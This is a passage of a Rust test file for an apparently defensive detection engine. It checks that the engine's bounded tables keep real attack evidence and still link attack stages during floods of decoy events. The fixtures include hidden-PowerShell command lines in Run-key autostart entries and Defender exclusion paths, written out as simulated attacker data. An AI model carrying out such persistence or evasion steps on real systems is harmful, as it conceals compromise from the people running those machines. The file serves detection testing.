//! Whoever fills a table must not choose what leaves it: decoys that arrive before, after and
//! around something real, which must still be followed.

use tripwarden_core::{
    AutostartEntry, AutostartKind, Change, EventKind, Finding, Level, RuleId, WinPath,
};

use super::tests::{Bench, SUSPECT, TOOL, facts};
use super::*;

const MINUTE: i64 = 60_000;
const POWERSHELL: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
/// Smaller tables, so that a flood takes little time.
const FINDINGS: usize = 40;
const KB: usize = 1_024;

fn limits() -> Limits {
    let limit = |records, bytes| Limit { records, bytes };
    Limits {
        processes: limit(400, 400 * KB),
        files: limit(400, 400 * KB),
        autostarts: limit(200, 200 * KB),
        settings: limit(200, 200 * KB),
        findings: limit(FINDINGS, 400 * KB),
    }
}

/// A value of the registry that starts a hidden PowerShell: anyone can write it, and its finding
/// is of the highest level at once.
fn hidden_value(index: usize, chars: usize) -> EventKind {
    EventKind::Autostart {
        change: Change::Added,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: format!("decoy{index}"),
            command: format!("powershell -w hidden -c {}", "x".repeat(chars)),
            target: Some(WinPath::new(POWERSHELL)),
        },
        suspects: Vec::new(),
    }
}

/// The first stage of an attack: an unsigned program that starts others like it, with lines so
/// long that the finding is too.
fn first_stage(bench: &mut Bench) -> u64 {
    let line = "s".repeat(2_048);
    bench.send(facts(SUSPECT));
    bench.start(1, None, SUSPECT, &line);
    for pid in 2..10 {
        bench.start(pid, Some(1), SUSPECT, &line);
    }
    let found = finding_with(bench, 1).expect("the first stage is seen");
    assert_eq!(
        bench.engine.finding(found).map(|f| f.level),
        Some(Level::Info)
    );
    found
}

/// The second: one of them runs a hidden PowerShell.
fn second_stage(bench: &mut Bench) -> Finding {
    second_stage_of(bench, 2)
}

fn second_stage_of(bench: &mut Bench, parent: u32) -> Finding {
    bench
        .send(EventKind::ProcessStarted {
            process: super::tests::key(100),
            parent: Some(super::tests::key(parent)),
            image: Some(WinPath::new(POWERSHELL)),
            command_line: Some("powershell -w hidden -c x".into()),
        })
        .pop()
        .expect("the second stage is seen")
}

fn finding_with(bench: &Bench, pid: u32) -> Option<u64> {
    let process = bench.engine.processes.get(&super::tests::key(pid))?;
    process.groups.first().copied()
}

#[test]
fn the_stages_of_an_attack_join_through_a_flood_of_long_values() {
    // Before the first stage, between the two, and both.
    for (before, between) in [(200, 0), (0, 200), (100, 100)] {
        let mut bench = Bench::with(limits());
        for index in 0..before {
            bench.send(hidden_value(index, 7_000));
        }
        let found = first_stage(&mut bench);
        bench.at += 3 * MINUTE;
        for index in 0..between {
            bench.send(hidden_value(before + index, 7_000));
        }
        bench.at += 4 * MINUTE;
        let finding = second_stage(&mut bench);
        assert_eq!(finding.level, Level::High, "{before} {between}");
        assert_eq!(finding.id, found, "{before} {between}");
        let rules: Vec<RuleId> = finding.clues.iter().map(|clue| clue.rule).collect();
        assert!(rules.contains(&RuleId::UnsignedUnusualFolder));
        assert_eq!(bench.command(1), Some(2_048), "values are closed instead");
        let limit = bench.engine.limits.findings;
        assert!(bench.engine.memory.findings.bytes <= limit.bytes);
        bench.counted_right();
    }
}

#[test]
fn the_stages_of_an_attack_join_through_a_flood_of_many_values() {
    let mut bench = Bench::with(limits());
    let found = first_stage(&mut bench);
    for index in 0..150 {
        bench.send(hidden_value(index, 10));
        bench.at += 1_000;
    }
    let finding = second_stage(&mut bench);
    assert_eq!((finding.id, finding.level), (found, Level::High));
}

/// A program of its own that runs a hidden PowerShell: two clues, of the highest level.
fn decoy_program(bench: &mut Bench, index: u32, line: &str) {
    let image = format!(r"C:\Users\u\AppData\Local\Temp\d{index}\d.exe");
    let pid = 1_000 + 2 * index;
    bench.send(facts(&image));
    bench.start(pid, None, &image, line);
    bench.start(pid + 1, Some(pid), POWERSHELL, "powershell -w hidden -c x");
}

#[test]
fn an_older_finding_closes_before_a_recent_one_of_a_lower_level() {
    let mut bench = Bench::with(limits());
    for index in 0..30 {
        decoy_program(&mut bench, index, "");
    }
    bench.at += 11 * MINUTE;
    // Two events: a pause is believed when the second confirms it.
    bench.start(500, None, TOOL, "");
    let found = first_stage(&mut bench);
    for index in 30..60 {
        decoy_program(&mut bench, index, "");
    }
    bench.at += MINUTE;
    let finding = second_stage(&mut bench);
    assert_eq!((finding.id, finding.level), (found, Level::High));
    assert!(finding_with(&bench, 1_000).is_none(), "the oldest closed");
}

#[test]
fn a_finding_just_opened_stays_among_recent_ones_of_a_higher_level() {
    let mut bench = Bench::with(limits());
    for index in 0..100 {
        decoy_program(&mut bench, index, "");
    }
    let found = first_stage(&mut bench);
    bench.at += MINUTE;
    for index in 100..110 {
        decoy_program(&mut bench, index, "");
    }
    let finding = second_stage(&mut bench);
    assert_eq!((finding.id, finding.level), (found, Level::High));
}

#[test]
fn among_old_findings_the_lowest_level_closes_first() {
    let mut bench = Bench::with(limits());
    decoy_program(&mut bench, 0, "");
    for index in 0..38 {
        let image = format!(r"C:\Users\u\AppData\Local\Temp\w{index}\w.exe");
        bench.send(facts(&image));
        bench.start(index + 10, None, &image, "");
    }
    bench.at += 11 * MINUTE;
    for index in 1..8 {
        decoy_program(&mut bench, index, "");
    }
    bench.at += MINUTE;
    bench.start(500, None, TOOL, "");
    assert!(
        finding_with(&bench, 1_000).is_some(),
        "high, and the oldest"
    );
    assert!(finding_with(&bench, 10).is_none(), "of little weight");
    assert!(finding_with(&bench, 47).is_some(), "no more than needed");
}

#[test]
fn long_lines_are_cut_before_a_finding_closes() {
    let mut bench = Bench::with(limits());
    let line = "l".repeat(2_048);
    let mut limits = limits();
    limits.findings.bytes = 130 * KB;
    bench.engine.limits = limits;
    for index in 0..30 {
        decoy_program(&mut bench, index, &line);
    }
    assert_eq!(bench.engine.groups.len(), 30);
    assert!(bench.engine.memory.findings.bytes <= 130 * KB);
    assert!(bench.command(1_000).is_some_and(|length| length < 300));
    assert_eq!(bench.command(1_058), Some(2_048), "the last");
    bench.counted_right();
}

#[test]
fn recent_findings_close_only_when_nothing_else_is_left() {
    let mut bench = Bench::with(limits());
    for index in 0..500 {
        decoy_program(&mut bench, index, "");
        bench.at += 100;
    }
    let groups = &bench.engine.groups;
    // The number is looked at while time passes, and not at every event.
    assert!(groups.len() >= FINDINGS / 2, "{}", groups.len());
    let last = finding_with(&bench, 1_000 + 2 * 499);
    assert!(last.is_some(), "the newest is followed");
    bench.at += 11 * MINUTE;
    bench.start(1, None, TOOL, "");
    bench.start(2, None, TOOL, "");
    bench.counted_right();
}

#[test]
fn a_value_and_the_program_that_wrote_it_join_through_a_flood() {
    let mut bench = Bench::with(limits());
    bench.send(facts(SUSPECT));
    bench.start(1, None, TOOL, "");
    let written = bench.send(EventKind::Autostart {
        change: Change::Added,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: "real".into(),
            command: SUSPECT.into(),
            target: Some(WinPath::new(SUSPECT)),
        },
        suspects: vec![super::tests::key(1)],
    });
    for index in 0..150 {
        bench.send(hidden_value(index, 10));
        bench.at += 1_000;
    }
    // Not of the file that the value starts: only the program that wrote it tells they belong
    // together.
    bench.start(2, Some(1), POWERSHELL, "powershell -w hidden -c x");
    assert_eq!(finding_with(&bench, 2), Some(written[0].id));
}

/// A value that starts an unsigned program, written by nobody knows whom.
fn unsigned_value(change: Change) -> EventKind {
    EventKind::Autostart {
        change,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: "real".into(),
            command: SUSPECT.into(),
            target: Some(WinPath::new(SUSPECT)),
        },
        suspects: Vec::new(),
    }
}

/// The program that the value starts runs a hidden PowerShell.
fn program_of_the_value(bench: &mut Bench) -> Finding {
    bench.start(1, None, SUSPECT, "");
    second_stage_of(bench, 1)
}

#[test]
fn a_value_and_its_program_join_after_more_long_values_than_the_table_holds() {
    let mut limits = limits();
    // As many bytes for each record as in the real table.
    limits.autostarts = Limit {
        records: 1_000,
        bytes: 1_600 * KB,
    };
    let mut bench = Bench::with(limits);
    bench.send(facts(SUSPECT));
    let first = bench.send(unsigned_value(Change::Added)).remove(0);
    for index in 0..600 {
        bench.send(hidden_value(index, 7_000));
        bench.at += 100;
    }
    let finding = program_of_the_value(&mut bench);
    assert!(finding.id == first.id || finding.supersedes.contains(&first.id));
    let rules: Vec<RuleId> = finding.clues.iter().map(|clue| clue.rule).collect();
    assert!(rules.contains(&RuleId::AutostartUnsigned), "{rules:?}");
    bench.counted_right();
}

#[test]
fn a_value_removed_or_replaced_and_its_program_join_through_a_flood() {
    // Its clue has no entry to go back to: closing the finding would lose it.
    let mut replaced = unsigned_value(Change::Added);
    if let EventKind::Autostart { entry, .. } = &mut replaced {
        entry.command = format!("{SUSPECT} -again");
    }
    for then in [unsigned_value(Change::Removed), replaced] {
        let mut bench = Bench::with(limits());
        bench.send(facts(SUSPECT));
        let first = bench.send(unsigned_value(Change::Added)).remove(0);
        bench.send(then.clone());
        for index in 0..600 {
            bench.send(hidden_value(index, 10));
            bench.at += 100;
        }
        let finding = program_of_the_value(&mut bench);
        assert_eq!((finding.id, finding.level), (first.id, Level::High));
        bench.counted_right();
    }
}

#[test]
fn what_is_awaited_leaves_only_when_the_rest_is_not_enough() {
    let limit = Limit {
        records: 100,
        bytes: 1_000,
    };
    let leave = |others: usize, awaited: usize, bytes: usize| {
        let records = (0..others + awaited).map(|index| Loose {
            key: index,
            bytes,
            awaited: index >= others,
            worth: 0,
            crowd: 0,
            seen: index as i64,
        });
        let holds = Limit {
            records: others + awaited,
            bytes: (others + awaited) * bytes,
        };
        let records: Vec<_> = records.collect();
        let room = room(&records, holds, limit);
        leaving(records, room)
    };
    assert!(leave(50, 50, 1).is_empty());
    assert_eq!(leave(50, 51, 1), (0..13).collect::<Vec<_>>());
    assert_eq!(leave(10, 95, 1), (0..10).collect::<Vec<_>>());
    assert_eq!(leave(1, 101, 1), (0..14).collect::<Vec<_>>());
    assert_eq!(leave(1, 11, 100), (0..4).collect::<Vec<_>>());
}

#[test]
fn what_cannot_leave_does_not_take_all_the_room() {
    let limit = Limit {
        records: 100,
        bytes: 1_000,
    };
    let leave = |loose: usize| {
        let records = (0..loose).map(|index| Loose {
            key: index,
            bytes: 10,
            awaited: false,
            worth: 0,
            crowd: 0,
            seen: index as i64,
        });
        let holds = Limit {
            records: loose + 500,
            bytes: loose * 10 + 50_000,
        };
        let records: Vec<_> = records.collect();
        let room = room(&records, holds, limit);
        leaving(records, room)
    };
    assert!(leave(25).is_empty());
    assert_eq!(leave(26), (0..5).collect::<Vec<_>>());
}

const REAL: &str = r"C:\Users\u\AppData\Roaming\Net\net.exe";

/// An autostart entry with a command this long. Its file is `target`.
fn value(name: &str, chars: usize, target: &str) -> EventKind {
    EventKind::Autostart {
        change: Change::Added,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: name.into(),
            command: "x".repeat(chars),
            target: Some(WinPath::new(target)),
        },
        suspects: Vec::new(),
    }
}

fn knows(bench: &Bench, name: &str) -> bool {
    let mut known = bench.engine.autostarts.values();
    known.any(|known| known.entry.name == name)
}

/// Sends decoys of this length, whose file is known already and signed.
fn known_values(bench: &mut Bench, from: usize, count: usize, chars: usize) {
    let mut signed = facts(TOOL);
    if let EventKind::FileFacts { facts } = &mut signed {
        facts.signature = Some(Signature::Microsoft);
    }
    bench.send(signed);
    for index in from..from + count {
        bench.send(value(&format!("decoy{index}"), chars, TOOL));
    }
}

#[test]
fn an_entry_waits_for_its_file_however_long_it_is() {
    // Short decoys and long ones, before the real one, after it, and both.
    for chars in [100, 9_000] {
        let many = 600 * KB / (chars + 500);
        for (before, after) in [(many, 0), (0, many), (many, many)] {
            let mut bench = Bench::with(limits());
            bench.engine.limits.autostarts.records = 5_000;
            known_values(&mut bench, 0, before, chars);
            bench.send(value("real", 9_000, REAL));
            known_values(&mut bench, before, after, chars);
            let found = bench.send(facts(REAL));
            let rules: Vec<RuleId> = found
                .iter()
                .flat_map(|finding| &finding.clues)
                .map(|clue| clue.rule)
                .collect();
            assert_eq!(
                rules,
                [RuleId::AutostartUnsigned],
                "{chars} {before} {after}"
            );
            assert!(bench.engine.memory.autostarts.bytes <= 200 * KB);
            bench.counted_right();
        }
    }
}

#[test]
fn an_entry_waits_among_more_entries_than_the_table_holds() {
    for (before, after) in [(1_500, 0), (0, 1_500), (700, 700)] {
        let mut bench = Bench::with(limits());
        bench.engine.limits.autostarts.bytes = 10 * MB;
        known_values(&mut bench, 0, before, 10);
        bench.send(value("real", 10, REAL));
        known_values(&mut bench, before, after, 10);
        bench.at += MINUTE;
        assert_eq!(bench.send(facts(REAL)).len(), 1, "{before} {after}");
        // The number is looked at every thousand events.
        let held = bench.engine.autostarts.len();
        assert!(held <= 1_200, "{held}: {before} {after}");
    }
}

#[test]
fn a_place_is_not_held_for_ever_by_a_file_that_never_comes() {
    let mut bench = Bench::with(limits());
    bench.send(value("late", 9_000, REAL));
    bench.at += 3 * MINUTE;
    known_values(&mut bench, 0, 40, 9_000);
    assert!(!knows(&bench, "late"));
}

#[test]
fn entries_that_wait_leave_room_for_the_ordinary_ones() {
    let mut bench = Bench::with(limits());
    for index in 0..100 {
        let target = format!(r"C:\Program Files\App{index}\app.exe");
        bench.send(value(&format!("app{index}"), 100, &target));
    }
    bench.at += 3 * MINUTE;
    // Of files that do not exist.
    for index in 0..60 {
        let target = format!(r"C:\{index}.exe");
        bench.send(value(&format!("decoy{index}"), 9_000, &target));
    }
    for index in 0..100 {
        assert!(knows(&bench, &format!("app{index}")), "{index}");
    }
    assert!(knows(&bench, "decoy59"));
    bench.counted_right();
}

#[test]
fn an_entry_with_a_clue_that_waits_leaves_after_the_ordinary_ones() {
    let mut bench = Bench::with(limits());
    bench.send(value("real", 9_000, REAL));
    assert_eq!(bench.send(facts(REAL)).len(), 1);
    // A day later its finding is closed.
    bench.at += 25 * 60 * MINUTE;
    bench.start(1, None, TOOL, "");
    bench.start(2, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    known_values(&mut bench, 0, 500, 1_000);
    assert!(!knows(&bench, "decoy0"));
    // When the program runs, both clues are in one finding.
    bench.start(3, None, REAL, "");
    bench.send(super::tests::known_malware(REAL));
    let clues = bench
        .engine
        .groups
        .values()
        .map(|group| group.entries.len());
    assert_eq!(clues.collect::<Vec<_>>(), [2]);
}

#[test]
fn the_oldest_settings_leave_first_and_those_of_open_findings_stay() {
    let mut bench = Bench::with(limits());
    let long = |index: usize| super::tests::exclusion(format!(r"C:\{index}\{}", "w".repeat(3_000)));
    let known = |bench: &Bench, index: usize| {
        let start = format!(r"c:\{index}\");
        bench.engine.settings.keys().any(
            |setting| matches!(setting, Setting::Exclusion(_, value) if value.starts_with(&start)),
        )
    };
    bench.send(super::tests::exclusion(r"C:\0\short".into()));
    for index in 1..200 {
        bench.send(long(index));
        bench.at += MINUTE;
    }
    let open = bench.engine.groups.len();
    let kept = (0..200).filter(|&index| known(&bench, index)).count();
    assert!(!known(&bench, 0), "short, but the oldest");
    assert!((200 - open..200).all(|index| known(&bench, index)));
    assert!(kept > open, "{kept} of {open} open");
    bench.counted_right();
}

fn knows_file(bench: &Bench, path: &str) -> bool {
    bench.engine.files.contains_key(&WinPath::new(path))
}

fn many_files(bench: &mut Bench, count: usize, chars: usize) {
    for index in 0..count {
        bench.send(facts(&format!(r"C:\{index}\{}.dll", "y".repeat(chars))));
    }
}

#[test]
fn the_result_of_a_program_in_a_finding_stays() {
    let mut bench = Bench::with(limits());
    bench.send(facts(SUSPECT));
    bench.start(1, None, SUSPECT, "");
    let mut known = super::tests::known_malware(SUSPECT);
    if let EventKind::FileAnalysis { analysis } = &mut known {
        analysis.sha256 = Some(tripwarden_core::Sha256([1; 32]));
    }
    bench.send(known);
    bench.end(1);
    // Nothing is known against this one, but its finding shows what was read of it.
    let other = r"C:\Users\u\AppData\Local\Temp\b\o.exe";
    bench.send(facts(other));
    bench.start(3, None, other, "");
    bench.end(3);
    bench.at += 3 * MINUTE;
    many_files(&mut bench, 60, 9_000);
    many_files(&mut bench, 2_500, 10);
    bench.at += 3 * MINUTE;
    many_files(&mut bench, 2_500, 11);
    assert!(knows_file(&bench, other));
    // Started again, it is known at once for what it is.
    let found = bench.send(EventKind::ProcessStarted {
        process: super::tests::key(2),
        parent: None,
        image: Some(WinPath::new(SUSPECT)),
        command_line: None,
    });
    let clues = found.iter().flat_map(|finding| &finding.clues);
    let named = clues
        .filter(|clue| clue.rule == RuleId::KnownMalware)
        .count();
    assert_eq!(named, 2);
    bench.counted_right();
}

#[test]
fn files_leave_by_age_and_those_with_a_bad_result_last() {
    // Old when the flood comes, or in the middle of it.
    for (before, after) in [(0, 2_500), (1_500, 1_500)] {
        let mut bench = Bench::with(limits());
        many_files(&mut bench, before, 10);
        let bad = r"C:\Tools\bad.exe";
        bench.send(super::tests::known_malware(bad));
        // Its finding closes a day later.
        bench.at += 25 * 60 * MINUTE;
        bench.start(1, None, TOOL, "");
        bench.start(2, None, TOOL, "");
        assert!(bench.engine.groups.is_empty());
        bench.send(facts(TOOL));
        bench.at += 3 * MINUTE;
        many_files(&mut bench, after, 11);
        assert!(knows_file(&bench, bad), "{before} {after}");
        assert!(knows_file(&bench, TOOL), "the flood pushes out itself");
        // Now that all are old, only the result tells it from the others.
        bench.at += 3 * MINUTE;
        many_files(&mut bench, 2_500, 12);
        assert!(knows_file(&bench, bad), "{before} {after}");
        assert!(!knows_file(&bench, TOOL), "{before} {after}");
        assert!(bench.engine.files.len() <= 1_400);
        bench.counted_right();
    }
}

#[test]
fn a_long_path_just_read_stays_and_an_old_one_leaves_first() {
    let mut bench = Bench::with(limits());
    let long = |name: &str| format!(r"C:\{name}\{}.dll", "y".repeat(9_000));
    bench.send(facts(&long("old")));
    bench.at += 3 * MINUTE;
    bench.send(facts(TOOL));
    for index in 0..1_500 {
        bench.send(facts(&format!(r"C:\Program Files\App\{index}.dll")));
    }
    assert!(!knows_file(&bench, &long("old")));
    bench.send(facts(&long("new")));
    assert!(knows_file(&bench, &long("new")));
    bench.at += 3 * MINUTE;
    many_files(&mut bench, 100, 9_000);
    let short = bench
        .engine
        .files
        .keys()
        .filter(|path| path.text.len() < 100);
    assert!(short.count() > 100, "the flood pushes out itself");
}

#[test]
fn an_entry_waits_after_others_that_wait_too() {
    let mut bench = Bench::with(limits());
    for index in 0..60 {
        let target = format!(r"C:\{index}.exe");
        bench.send(value(&format!("decoy{index}"), 9_000, &target));
    }
    bench.send(value("real", 9_000, REAL));
    known_values(&mut bench, 100, 60, 9_000);
    assert_eq!(bench.send(facts(REAL)).len(), 1);
}

#[test]
fn removed_entries_leave_first_then_long_ones_then_the_oldest() {
    let mut bench = Bench::with(limits());
    known_values(&mut bench, 0, 1, 100);
    bench.send(value("long", 9_000, TOOL));
    for index in 0..8 {
        let gone = value(&format!("gone{index}"), 9_000, TOOL);
        let EventKind::Autostart { entry, .. } = &gone else {
            unreachable!()
        };
        let removed = EventKind::Autostart {
            change: Change::Removed,
            entry: entry.clone(),
            suspects: Vec::new(),
        };
        bench.send(gone);
        bench.send(removed);
    }
    let mut index = 100;
    while knows(&bench, "gone0") {
        known_values(&mut bench, index, 1, 9_000);
        index += 1;
    }
    assert!(knows(&bench, "long"), "older, but still there");
    known_values(&mut bench, 200, 60, 9_000);
    assert!(!knows(&bench, "long"));
    assert!(knows(&bench, "decoy0"), "older, but short");
}

#[test]
fn what_an_open_finding_is_about_stays_whatever_it_takes() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings = Limit {
        records: 1_000,
        bytes: 10 * MB,
    };
    for index in 0..150 {
        bench.send(hidden_value(index, 3_000));
        bench.send(super::tests::exclusion(format!(
            r"C:\{index}\{}",
            "w".repeat(3_000)
        )));
    }
    assert_eq!(bench.engine.groups.len(), 300);
    assert_eq!(bench.engine.autostarts.len(), 150);
    assert_eq!(bench.engine.settings.len(), 150);
}

#[test]
fn settings_have_a_limit_of_number_and_the_removed_leave_first() {
    let mut bench = Bench::with(limits());
    let numbered = |index: usize| super::tests::exclusion(format!(r"C:\Folder\{index}"));
    let removed = |index: usize| EventKind::DefenderExclusion {
        change: Change::Removed,
        kind: tripwarden_core::ExclusionKind::Path,
        value: format!(r"C:\Folder\{index}"),
        suspects: Vec::new(),
    };
    let known = |bench: &Bench, index: usize| {
        let kind = tripwarden_core::ExclusionKind::Path;
        let setting = Setting::exclusion(kind, &format!(r"C:\Folder\{index}"));
        bench.engine.settings.contains_key(&setting)
    };
    for index in 0..1_300 {
        bench.send(numbered(index));
    }
    assert!(bench.engine.settings.len() <= 1_200);
    // A day later they are of closed findings, and the next ones push them out.
    let mut bench = Bench::with(limits());
    for index in 0..210 {
        bench.send(numbered(index));
    }
    for index in 100..130 {
        bench.send(removed(index));
    }
    bench.at += 25 * 60 * MINUTE;
    bench.start(1, None, TOOL, "");
    bench.start(2, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    // The thirty removed, and the five oldest.
    assert!(known(&bench, 5));
    assert!(!known(&bench, 129));
    assert_eq!(bench.engine.settings.len(), 175);
}

/// Programs that ended, of a file that is known and signed, with a path this long.
fn ended_programs(bench: &mut Bench, from: u32, count: u32, chars: usize) {
    let image = format!(r"C:\Program Files\{}\p.exe", "p".repeat(chars));
    let mut signed = facts(&image);
    if let EventKind::FileFacts { facts } = &mut signed {
        facts.signature = Some(Signature::Microsoft);
    }
    bench.send(signed);
    for pid in from..from + count {
        bench.start(pid, None, &image, "");
        bench.end(pid);
    }
}

#[test]
fn a_program_that_just_ended_waits_for_its_file() {
    let long = format!(r"C:\Users\u\AppData\Local\Temp\{}\s.exe", "s".repeat(3_000));
    for image in [SUSPECT, &long] {
        for (before, after) in [(300, 0), (0, 300), (300, 300)] {
            let mut bench = Bench::with(limits());
            ended_programs(&mut bench, 1_000, before, 3_000);
            bench.start(1, None, image, "");
            bench.end(1);
            ended_programs(&mut bench, 10_000, after, 3_000);
            ended_programs(&mut bench, 20_000, 4 * after, 10);
            let found = bench.send(facts(image));
            assert_eq!(found.len(), 1, "{before} {after}");
            assert!(bench.engine.memory.processes.bytes <= 400 * KB);
            bench.counted_right();
        }
    }
}

#[test]
fn a_program_that_ended_does_not_wait_for_ever() {
    let mut bench = Bench::with(limits());
    bench.start(1, None, SUSPECT, "");
    bench.end(1);
    bench.at += 3 * MINUTE;
    ended_programs(&mut bench, 1_000, 150, 3_000);
    assert_eq!(bench.command(1), None);
}

#[test]
fn programs_that_wait_leave_before_the_running_ones() {
    let mut bench = Bench::with(limits());
    // One of them with a long path, of which nothing more is awaited.
    let long = format!(r"C:\Program Files\{}\l.exe", "l".repeat(5_000));
    bench.send(facts(&long));
    bench.start(1, None, &long, "");
    bench.start(2, None, TOOL, "");
    for pid in 10..300 {
        let image = format!(r"C:\{pid}\{}.exe", "x".repeat(3_000));
        bench.start(pid, None, &image, "");
        bench.end(pid);
    }
    assert!(bench.command(1).is_some());
    assert!(bench.command(2).is_some());
    // Now running ones that never end.
    for pid in 2_000..2_300 {
        let image = format!(r"C:\{pid}\{}.exe", "x".repeat(5_000));
        bench.send(facts(&image));
        bench.start(pid, None, &image, "");
    }
    assert_eq!(bench.command(1), None, "the oldest of the long ones");
    assert!(bench.command(2).is_some(), "older, but short");
    assert!(bench.command(2_299).is_some());
    bench.counted_right();
}

#[test]
fn a_line_is_cut_once() {
    let mut bench = Bench::with(limits());
    bench.start(1, None, TOOL, &"x".repeat(2_000));
    bench.start(2, None, TOOL, &"è".repeat(100));
    bench.start(3, None, TOOL, &"è".repeat(2_000));
    let mut cut = |pid| bench.engine.shorten_line(super::tests::key(pid));
    assert!(cut(1) && cut(3));
    assert!(!cut(1) && !cut(2) && !cut(3));
}

#[test]
fn programs_that_ended_leave_the_long_ones_first_and_have_a_limit_of_number() {
    let mut bench = Bench::with(limits());
    ended_programs(&mut bench, 1, 1, 10);
    ended_programs(&mut bench, 1_000, 200, 5_000);
    assert!(bench.command(1).is_some(), "the oldest, but short");
    assert_eq!(bench.command(1_000), None);
    bench.engine.limits.processes.bytes = 10 * MB;
    ended_programs(&mut bench, 2_000, 2_000, 10);
    // Two events each, and the number is looked at every thousand.
    assert!(bench.engine.processes.len() <= 400 + 500);
    bench.counted_right();
}

#[test]
fn tables_give_back_their_room_when_few_records_are_left() {
    let mut table: HashMap<usize, ()> = (0..10_000).map(|index| (index, ())).collect();
    let grown = table.capacity();
    table.retain(|index, ()| *index < grown / 4);
    give_back(&mut table);
    // The places of what was removed are not all counted as free.
    let kept = table.capacity();
    assert!(kept > grown / 2, "a quarter is still used");
    table.retain(|index, ()| *index < 1_000);
    give_back(&mut table);
    assert_eq!(table.len(), 1_000);
    assert!((2_000..kept / 2).contains(&table.capacity()));
    // Never for the small ones.
    let mut table: HashMap<usize, ()> = HashMap::with_capacity(500);
    let small = table.capacity();
    give_back(&mut table);
    assert_eq!(table.capacity(), small);
}

#[test]
fn tables_give_back_once_a_minute_at_most() {
    let mut bench = Bench::new();
    bench.start(1, None, TOOL, "");
    bench.engine.threats.reserve(5_000);
    bench.at += 40_000;
    bench.start(2, None, TOOL, "");
    assert!(bench.engine.threats.capacity() >= 5_000);
    bench.at += 40_000;
    bench.start(3, None, TOOL, "");
    assert!(bench.engine.threats.capacity() < 100);
}

#[test]
fn every_table_gives_back() {
    let mut bench = Bench::new();
    bench.start(1, None, TOOL, "");
    let engine = &mut bench.engine;
    engine.processes.reserve(5_000);
    engine.running.reserve(5_000);
    engine.by_image.reserve(5_000);
    for processes in engine.by_image.values_mut() {
        processes.reserve(5_000);
    }
    engine.encoded_children.reserve(5_000);
    engine.files.reserve(5_000);
    engine.autostarts.reserve(5_000);
    engine.by_target.reserve(5_000);
    engine.settings.reserve(5_000);
    engine.threats.reserve(5_000);
    engine.member_files.reserve(5_000);
    engine.file_groups.reserve(5_000);
    engine.give_back();
    let largest = [
        engine.processes.capacity(),
        engine.running.capacity(),
        engine.by_image.capacity(),
        engine.by_image.values().map(Vec::capacity).sum(),
        engine.encoded_children.capacity(),
        engine.files.capacity(),
        engine.autostarts.capacity(),
        engine.by_target.capacity(),
        engine.settings.capacity(),
        engine.threats.capacity(),
        engine.member_files.capacity(),
        engine.file_groups.capacity(),
    ];
    assert!(largest.iter().all(|&places| places < 100), "{largest:?}");
}

#[test]
fn files_have_a_limit_of_number() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.files.bytes = 10 * MB;
    many_files(&mut bench, 2_500, 10);
    // It is looked at every thousand events.
    assert!(bench.engine.files.len() <= 1_400);
    assert!(knows_file(
        &bench,
        &format!(r"C:\2499\{}.dll", "y".repeat(10))
    ));
}

/// Opens this many findings of programs, all recent.
fn programs_with_a_finding(bench: &mut Bench, count: usize) {
    for index in 0..u32::try_from(count).expect("few") {
        decoy_program(bench, index, "");
    }
}

#[test]
fn a_finding_is_returned_before_it_can_close() {
    // With the table full of recent findings, the one about a value is the first to close.
    let mut full = Limits::default();
    for limits in [limits(), full] {
        let mut bench = Bench::with(limits);
        programs_with_a_finding(&mut bench, limits.findings.records);
        assert_eq!(bench.engine.groups.len(), limits.findings.records);
        bench.at += 31_000;
        let found = bench.send(hidden_value(1, 10));
        assert_eq!(found.len(), 1, "of {}", limits.findings.records);
        assert!(bench.engine.groups.len() <= limits.findings.records);
        bench.counted_right();
    }
    full.findings.bytes = 1;
    let mut bench = Bench::with(full);
    assert_eq!(bench.send(hidden_value(1, 10)).len(), 1);
}

#[test]
fn an_old_finding_that_changes_is_returned_before_it_closes() {
    let mut bench = Bench::with(limits());
    bench.send(facts(SUSPECT));
    let first = bench.send(unsigned_value(Change::Added)).remove(0);
    assert!(!first.actions.is_empty());
    let start = bench.at;
    // Two events: a pause is believed when the second confirms it.
    bench.at = start + 24 * 60 * MINUTE - 20_000;
    bench.start(500, None, TOOL, "");
    bench.start(501, None, TOOL, "");
    // The event that makes it a day old is also the one that undoes the value.
    bench.at += 40_000;
    let found = bench.send(unsigned_value(Change::Removed));
    assert_eq!(found.len(), 1);
    assert_ne!(found[0].actions, first.actions);
    bench.at += 31_000;
    bench.start(502, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
}

fn clues_about(bench: &Bench, name: &str) -> usize {
    let groups = bench.engine.groups.values();
    let clues = groups.flat_map(|group| &group.entries);
    clues
        .filter(|entry| matches!(&entry.clue.subject, Subject::Autostart(of) if of.name == name))
        .count()
}

#[test]
fn many_values_of_one_file_are_one_finding_that_does_not_keep_them_all() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings.bytes = 4 * MB;
    bench.send(facts(REAL));
    let first = bench.send(value("v0", 3_000, REAL)).remove(0).id;
    for index in 1..400 {
        bench.send(value(&format!("v{index}"), 3_000, REAL));
    }
    assert_eq!(bench.engine.groups.keys().collect::<Vec<_>>(), [&first]);
    let held = bench.engine.memory.autostarts.bytes;
    // The hundred with a clue in the finding, and what the table may hold.
    assert!(held <= (100 * 4 + 250) * KB, "{held}");
    bench.counted_right();
    // Listed again, those without a clue in it are not news.
    let mut again = 0;
    for index in 0..400 {
        if knows(&bench, &format!("v{index}")) {
            bench.send(value(&format!("v{index}"), 3_000, REAL));
            again += 1;
        }
    }
    assert!(again > 100);
    assert_eq!(bench.engine.groups.keys().collect::<Vec<_>>(), [&first]);
    // What the file does is still joined.
    bench.start(1, None, REAL, "");
    assert_eq!(second_stage_of(&mut bench, 1).id, first);
    bench.counted_right();
}

#[test]
fn many_exclusions_of_one_program_are_one_finding_that_does_not_keep_them_all() {
    let mut bench = Bench::with(limits());
    bench.start(1, None, TOOL, "");
    for index in 0..400 {
        let mut exclusion = super::tests::exclusion(format!(r"C:\{index}\{}", "w".repeat(3_000)));
